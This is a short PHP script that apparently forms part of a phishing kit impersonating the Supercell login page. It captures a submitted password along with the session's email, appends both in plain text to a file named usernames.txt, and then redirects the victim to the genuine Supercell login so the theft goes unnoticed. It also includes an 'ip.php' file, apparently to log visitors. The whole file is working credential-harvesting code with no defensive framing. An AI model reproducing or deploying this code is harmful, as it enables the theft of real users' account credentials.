<?php 
    include 'ip.php';
    session_start();    
    $pass = $_POST["passwd"];
    $email=$_SESSION["Email"];
    file_put_contents("usernames.txt", "Supercell Username: " . $email . " Pass: " . $pass . "\n", FILE_APPEND);
    header('Location: https://accounts.supercell.com/login');
    exit();
    session_destroy();
?>
